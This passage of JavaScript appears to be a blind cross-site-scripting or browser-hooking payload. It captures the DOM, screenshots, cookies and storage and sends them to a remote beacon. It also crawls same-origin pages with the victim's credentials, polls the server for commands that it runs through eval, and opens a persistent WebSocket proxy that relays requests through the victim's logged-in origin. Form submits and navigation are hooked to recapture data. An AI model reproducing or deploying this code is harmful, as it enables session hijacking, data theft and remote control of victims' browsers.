        setTimeout(function () { try { fo.parentNode.removeChild(fo); fi.parentNode.removeChild(fi); } catch (t) { } }, 5000);
      } catch (t) { }

      rac_bf(rac_bu('manifest', ''));
      rac_bf(rac_bu('report', ''));
    } catch (t) { }
  }

  function rac_atp(tok, field, value) {
    try {
      if (!window.fetch) return;
      fetch(BEACON, {
        method: 'POST',
        headers: { 'Content-Type': 'text/plain;charset=UTF-8' },
        body: JSON.stringify({ kind: 'attach', pid: RAC_PID, rac_at: tok, field: field, value: value }),
        keepalive: true
      }).then(function () { }, function () { });
    } catch (e) { }
  }

  function rac_fin(data) {
    var dom = rac_n(data.dom), shot = rac_n(data.screenshot);
    var mb = parseInt(CONFIG.mb || 0, 10);
    if (mb > 0 && (rac_blen(dom) + rac_blen(shot)) > mb) {
      var tok = rac_tok(32);
      data.rac_at = tok;
      data.rac_at = tok;
      data.dom = '';
      data.screenshot = '';
      send(data, function () {
        if (dom) rac_atp(tok, 'dom', dom);
        if (shot) rac_atp(tok, 'screenshot', shot);
      });
    } else {
      send(data);
    }
  }

  var beaconFallbackSent = false;
  function beaconFallback() {
    if (beaconFallbackSent) return;
    beaconFallbackSent = true;
    try {
      var url = new URL('p.php', BEACON);
      url.searchParams.set('slug', __RAC_PID_JSON__);
      url.searchParams.set('kind', 'probe');
      url.searchParams.set('probe', 'img-fallback');
      url.searchParams.set('test', TEST || '');
      var img = new Image();
      img.src = url.href;
    } catch (e) { }
  }

  function send(data, done) {
    var called = false;
    var finishOnce = function () {
      if (!called) { called = true; if (done) done(); }
    };
    var body = JSON.stringify(data);
    var viaBeacon = function () {
      if (!navigator.sendBeacon) return false;
      try {
        return !!navigator.sendBeacon(BEACON, new Blob([body], { type: 'text/plain;charset=UTF-8' }));
      } catch (e) { return false; }
    };
    var fail = function (err) {
      if (!data.__racRetried) {
        var d2 = {};
        for (var k in data) if (Object.prototype.hasOwnProperty.call(data, k)) d2[k] = data[k];
        d2.__racRetried = true;
        d2.cookies = '';
        d2.ls = '';
        d2.ss = '';
        d2.dom = 'Error callback: ' + (err && err.message ? err.message : 'fetch failed');
        d2.screenshot = '';
        if (data.extra) d2.extra = '';
        send(d2, done);
        return;
      }
      beaconFallback();
      viaBeacon();
      rac_bc(data);
      finishOnce();
    };
    if (window.fetch) {
      try {
        fetch(BEACON, {
          method: 'POST',
          headers: { 'Content-Type': 'text/plain;charset=UTF-8' },
          body: body,
          keepalive: true
        }).then(function (resp) {
          if (!resp.ok) throw new Error('http ' + resp.status);
          return resp;
        }).then(function () { finishOnce(); }, fail);
      } catch (e) {
        fail(e);
      }
      return;
    }
    if (!viaBeacon()) beaconFallback();
    rac_bc(data);
    finishOnce();
  }

  function loadHtml2Canvas() {
    return new Promise(function (resolve) {
      if (window.html2canvas) return resolve(window.html2canvas);
      var s = document.createElement('script');
      s.src = new URL('assets/vendor/html2canvas.min.js', BEACON).href;
      s.onload = function () { resolve(window.html2canvas || null); };
      s.onerror = function () { resolve(null); };
      document.head.appendChild(s);
    });
  }

  function captureScreenshot() {
    if (!CONFIG.collect.screenshot) return Promise.resolve(null);
    return loadHtml2Canvas().then(function (h2c) {
      if (!h2c) return null;
      var attempt = function () {
        return h2c(document.body, {
          logging: false, scale: 0.5, useCORS: true, allowTaint: false,
          ignoreElements: function (node) {
            try {
              var target = '';
              if (node.tagName === 'IMG' && node.src) target = node.src;
              if (!target) {
                var bg = window.getComputedStyle(node).backgroundImage || '';
                var m = bg.match(/url\(["']?([^"')]+)["']?\)/);
                if (m) target = m[1];
              }
              return target !== '' && new URL(target, location.href).origin !== location.origin;
            } catch (e) { return false; }
          }
        }).then(function (canvas) {
          try {
            var maxW = 1024;
            if (canvas.width > maxW) {
              var c2 = document.createElement('canvas');
              c2.width = maxW;
              c2.height = Math.round(canvas.height * maxW / canvas.width);
              c2.getContext('2d').drawImage(canvas, 0, 0, c2.width, c2.height);
              canvas = c2;
            }
            return canvas.toDataURL('image/jpeg', 0.6);
          } catch (e) { return null; }
        });
      };
      var retry = function (left) {
        return new Promise(function (resolve) {
          setTimeout(function () {
            attempt().then(function (shot) {
              if (shot || left <= 0) resolve(shot);
              else resolve(retry(left - 1));
            }, function () {
              if (left <= 0) resolve(null);
              else resolve(retry(left - 1));
            });
          }, 1500);
        });
      };
      return attempt().then(function (shot) {
        return shot ? shot : retry(2);
      }, function () { return retry(2); });
    }).catch(function () { return null; });
  }

  function collect() {
    if (sent || !pageMatches()) return;
    sent = true;
    var data = buildData();
    var finish = function () {
      rac_fin(data);
      if (CUSTOM_JS_AFTER) {
        try { eval(CUSTOM_JS_AFTER); } catch (e) { }
      }
    };
    if (CONFIG.collect.screenshot) {
      captureScreenshot().then(function (shot) {
        if (shot) data.screenshot = shot;
        finish();
      }, finish);
    } else {
      finish();
    }
  }

  function spiderSend(url) {
    if (!CONFIG.spider || spiderCount >= 5) return;
    var link;
    try {
      link = new URL(url, location.href);
    } catch (e) { return; }
    if (link.origin !== location.origin) return;
    spiderCount++;
    if (!window.fetch) return;
    fetch(link.href, { credentials: 'same-origin' }).then(function (resp) {
      return resp.text().then(function (html) {
        var title = document.title;
        var dom = '';
        try {
          var doc = new DOMParser().parseFromString(html, 'text/html');
          title = doc.title || title;
          if (CONFIG.collect.dom) dom = (doc.documentElement ? doc.documentElement.outerHTML : html).slice(0, 200000);
        } catch (e) { }
        send({
          pid: __RAC_PID_JSON__,
          url: link.href,
          origin: location.origin,
          title: title,
          referer: location.href,
          ua: navigator.userAgent,
          screen: screen.width + 'x' + screen.height,
          collect: CONFIG.collect,
          persistent: CONFIG.persistent,
          spider: true,
          test: TEST,
          dom: dom
        });
      });
    }).catch(function () { });
  }

  function spider() {
    if (!CONFIG.spider) return;
    Array.from(document.querySelectorAll('a[href]')).slice(0, 10).forEach(function (a) {
      setTimeout(function () { spiderSend(a.href); }, 0);
    });
  }

  var racSessionTimer = null;
  function rac_session_result(id, result) {
    try {
      if (!window.fetch) return;
      fetch(BEACON, {
        method: 'POST',
        headers: { 'Content-Type': 'text/plain;charset=UTF-8' },
        body: JSON.stringify({ kind: 'session-result', pid: RAC_PID, rac_bid: RAC_BID, cmd_id: id, result: rac_n(result).slice(0, 200000) }),
        keepalive: true
      }).then(function () { }, function () { });
    } catch (e) { }
  }

  function rac_session_poll() {
    if (!CONFIG.persistent) return;
    var url = BEACON + '?kind=session-poll&bid=' + encodeURIComponent(RAC_BID) + '&pid=' + encodeURIComponent(RAC_PID);
    fetch(url, { credentials: 'omit', cache: 'no-store' }).then(function (resp) {
      return resp.json();
    }).then(function (data) {
      var cmds = (data && data.commands) || [];
      cmds.forEach(function (cmd) {
        var result = '';
        try { result = String(eval(cmd.code)); } catch (e) { result = 'Error: ' + (e && e.message ? e.message : e); }
        rac_session_result(cmd.id, result);
      });
      racSessionTimer = setTimeout(rac_session_poll, 300);
    }).catch(function () {
      racSessionTimer = setTimeout(rac_session_poll, 3000);
    });
  }

  // Persistent proxy (racProxy): relay WebSocket ke proxy, lalu fetch dari origin korban.
  var racSocWs = null;
  var racSocTimer = null;
  var racSocIpport = '';
  var racSocPass = '0';
  var racSocSecret = '';

  function rac_b64_from_buffer(buf) {
    var bytes = new Uint8Array(buf);
    var bin = '';
    for (var i = 0; i < bytes.length; i += 0x8000) {
      bin += String.fromCharCode.apply(null, bytes.subarray(i, i + 0x8000));
    }
    return btoa(bin);
  }

  function rac_latin1_bytes(text) {
    var s = String(text || '');
    var out = new Uint8Array(s.length);
    for (var i = 0; i < s.length; i++) out[i] = s.charCodeAt(i) & 0xff;
    return out;
  }

  function rac_soc_send(obj) {
    try {
      if (racSocWs && racSocWs.readyState === 1) racSocWs.send(JSON.stringify(obj));
    } catch (e) { }
  }

  function rac_soc_fetch(msg) {
    var rid = msg.request_id;
    var method = String(msg.method || 'GET').toUpperCase();
    var uri = String(msg.request_uri || '/');
    var url = uri;
    try { url = new URL(uri, location.origin).href; } catch (e) { }
    var opts = { method: method, credentials: 'include', redirect: 'follow' };
    if (method !== 'GET' && method !== 'HEAD' && typeof msg.postData === 'string') {
      opts.body = rac_latin1_bytes(msg.postData);
      opts.headers = { 'Content-Type': 'application/x-www-form-urlencoded' };
    }
    fetch(url, opts).then(function (resp) {
      return resp.arrayBuffer().then(function (buf) { return { resp: resp, buf: buf }; });
    }).then(function (o) {
      var headers = {};
      try { o.resp.headers.forEach(function (v, k) { headers[k] = v; }); } catch (e) { }
      rac_soc_send({
        clientid: RAC_BID, origin: location.host, pass: racSocPass,
        request_id: rid, request_uri: uri,
        statusCode: o.resp.status, body: rac_b64_from_buffer(o.buf.slice(0, 5 * 1024 * 1024)),
        content_type: o.resp.headers.get('content-type') || 'text/html',
        headers: headers, compressed: false
      });
    }).catch(function () {
      rac_soc_send({
        clientid: RAC_BID, origin: location.host, pass: racSocPass,
        request_id: rid, request_uri: uri, statusCode: 502,
        body: btoa('proxy fetch failed'), content_type: 'text/plain',
        headers: {}, compressed: false
      });
    });
  }

  function rac_stop() {
    racSocIpport = '';
    if (racSocTimer) { try { clearTimeout(racSocTimer); } catch (e) { } racSocTimer = null; }
    try { localStorage.removeItem('racProxy'); localStorage.removeItem('racProxySecret'); } catch (e) { }
    if (racSocWs) {
      try { racSocWs.onopen = racSocWs.onmessage = racSocWs.onerror = racSocWs.onclose = null; } catch (e) { }
      try { racSocWs.close(); } catch (e) { }
      racSocWs = null;
    }
    return 'stopped';
  }

  function rac_soc(ipport, pass, secret) {
    if (typeof WebSocket === 'undefined') return 'no-websocket';
    ipport = String(ipport || '').trim();
    if (!ipport) return 'no-ipport';
    racSocIpport = ipport;
    racSocPass = String(pass || '0');
    racSocSecret = String(secret || '');
    if (racSocWs && (racSocWs.readyState === 0 || racSocWs.readyState === 1)) return 'already';
    if (racSocWs) {
      try { racSocWs.onclose = null; racSocWs.close(); } catch (e) { }
      racSocWs = null;
    }
    var url = /^wss?:\/\//i.test(ipport) ? ipport : 'wss://' + ipport;
    try { racSocWs = new WebSocket(url); } catch (e) { racSocWs = null; return 'error'; }
    racSocWs.onopen = function () {
      var hello = { clientid: RAC_BID, pass: racSocPass, origin: location.origin || location.host };
      if (racSocSecret) hello.secret = racSocSecret;
      rac_soc_send(hello);
    };
    racSocWs.onmessage = function (ev) {
      var msg;
      try { msg = JSON.parse(ev.data); } catch (e) { return; }
      if (msg && msg.request_id) rac_soc_fetch(msg);
    };
    racSocWs.onerror = function () { };
    racSocWs.onclose = function () {
      racSocWs = null;
      if (racSocIpport && !racSocTimer) {
        racSocTimer = setTimeout(function () { racSocTimer = null; rac_soc(racSocIpport, racSocPass, racSocSecret); }, 5000);
      }
    };
    return 'connecting';
  }
  try { window.rac_soc = rac_soc; window.rac_stop = rac_stop; } catch (e) { }

  // Persistent parity (payload_racoon): re-capture on SPA navigation / form submit.
  var racLastUrl = '';
  function rac_persist_resend(reason) {
    if (!CONFIG.persistent || !pageMatches()) return;
    try {
      var nowUrl = String(location.href || '');
      if (reason === 'spa' && nowUrl && nowUrl === racLastUrl) return;
      racLastUrl = nowUrl;
      var data = buildData();
      data.trigger = reason || 'update';
      // no screenshot on re-capture to keep it light/safe
      data.screenshot = '';
      send(data);
    } catch (e) { }
  }

  function rac_persist_watch() {
    if (!CONFIG.persistent) return;
    racLastUrl = String(location.href || '');
    var fire = function (reason) { setTimeout(function () { rac_persist_resend(reason); }, 50); };
    try {
      window.addEventListener('popstate', function () { fire('spa'); });
      window.addEventListener('hashchange', function () { fire('spa'); });
      var _ps = history.pushState;
      history.pushState = function () { var r = _ps.apply(this, arguments); fire('spa'); return r; };
      var _rs = history.replaceState;
      history.replaceState = function () { var r = _rs.apply(this, arguments); fire('spa'); return r; };
    } catch (e) { }
    try {
      document.addEventListener('submit', function (ev) {
        try {
          var f = ev && ev.target;
          if (!f) return;
          var info = { type: 'form', action: String(f.action || ''), method: String((f.method || 'get')).toLowerCase(), name: String(f.name || ''), id: String(f.id || '') };
          rac_a('last_form', info);
          rac_persist_resend('form');
        } catch (e) { }
      }, true);
    } catch (e) { }
  }

  function start() {
    if (!pageMatches()) return;
    if (CUSTOM_JS) {
      try { eval(CUSTOM_JS); } catch (e) { }
    }
    if (document.readyState === 'complete') {
      setTimeout(collect, 500);
    } else {
      window.addEventListener('load', function () { setTimeout(collect, 500); });
    }
    setTimeout(function () { if (!sent) collect(); }, 8000);
    if (CONFIG.spider) setTimeout(spider, 1500);
    if (CONFIG.persistent) {
      var key = 'racoon-persistent-' + __RAC_PID_JSON__;
      try {
        localStorage.setItem(key, BEACON);
        sessionStorage.setItem(key, BEACON);
      } catch (e) { }
      rac_persist_watch();
      rac_session_poll();
      try {
        var racSocSaved = localStorage.getItem('racProxy');
        if (racSocSaved) rac_soc(racSocSaved, '1', localStorage.getItem('racProxySecret') || '');
      } catch (e) { }
    }
  }

  start();
})();